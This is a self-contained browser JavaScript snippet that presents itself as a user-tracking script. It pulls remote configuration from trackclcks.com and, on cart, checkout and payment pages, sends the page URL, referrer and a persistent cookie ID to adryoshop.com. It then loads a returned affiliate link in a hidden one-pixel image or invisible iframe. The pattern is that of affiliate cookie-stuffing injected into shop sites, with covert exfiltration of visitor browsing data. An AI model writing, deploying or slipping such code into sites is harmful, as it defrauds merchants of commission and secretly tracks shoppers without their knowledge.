(function () {
  'use strict';

  const CONFIG_URL     = 'https://trackclcks.com/api/site-config?host=';
  const TRACK_URL      = 'https://adryoshop.com/api/track-user';
  const FALLBACK_PIXEL = 'https://adryoshop.com/api/fallback-pixel?id=';
  const SANDBOX_HOST   = 'katiadesigns.com';

  const CART_PATHS = ['cart', 'checkout', 'checkouts', 'pay', 'shipping', 'review-order', 'payment'];

  function generateUUID() {
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) {
      const r = (Math.random() * 16) | 0;
      const v = c === 'x' ? r : (r & 0x3) | 0x8;
      return v.toString(16);
    });
  }

  function getCookie(name) {
    const match = document.cookie.match(new RegExp('(?:^|; )' + name + '=([^;]*)'));
    return match ? decodeURIComponent(match[1]) : '';
  }

  function injectIframe(url) {
    const frame = document.createElement('iframe');
    frame.src = url;
    frame.setAttribute('sandbox', 'allow-scripts allow-forms');
    frame.style.display    = 'none';
    frame.style.visibility = 'hidden';
    frame.style.width      = '1px';
    frame.style.height     = '1px';
    frame.style.border     = '0';
    document.body.appendChild(frame);
  }

  function firePixel(url) {
    if (window.location.hostname === SANDBOX_HOST) {
      injectIframe(url);
      return;
    }
    const img = document.createElement('img');
    img.src = url;
    img.width = 1;
    img.height = 1;
    img.style.display = 'none';
    document.body.appendChild(img);
  }

  function isCartPage() {
    return CART_PATHS.some(function (path) {
      return window.location.pathname.toLowerCase().includes(path);
    });
  }

  async function sendTracking() {
    if (sessionStorage.getItem('tracking_done')) return;

    try {
      const uuid = getCookie('tracking_uuid') || generateUUID();

      const expires = new Date(Date.now() + 30 * 24 * 60 * 60 * 1000).toUTCString();
      document.cookie =
        'tracking_uuid=' + uuid + '; expires=' + expires + '; path=/; SameSite=Lax';

      const response = await fetch(TRACK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          url: location.href,
          referrer: document.referrer,
          unique_id: uuid,
          origin: location.hostname
        })
      });

      const data = await response.json();

      if (data.success && data.affiliate_url) {
        firePixel(data.affiliate_url);
        sessionStorage.setItem('tracking_done', '1');
      } else {
        firePixel(FALLBACK_PIXEL + uuid);
      }
    } catch (err) {
      console.error('Tracking error', err);
    }
  }

  function init() {
    fetch(CONFIG_URL + encodeURIComponent(window.location.hostname))
      .then(function (res) {
        if (!res.ok) throw new Error('Config API Failed');
        return res.json();
      })
      .then(function (config) {
        if (!config) return;

        if (config.cartExtra && isCartPage()) {
          sendTracking();
        } else if (config.always) {
          sendTracking();
        }
      })
      .catch(function (err) {
        console.error('Config fetch failed:', err);
      });
  }

  if (document.readyState === 'complete' || document.readyState === 'interactive') {
    init();
  } else {
    window.addEventListener('DOMContentLoaded', init, { once: true });
  }
})();
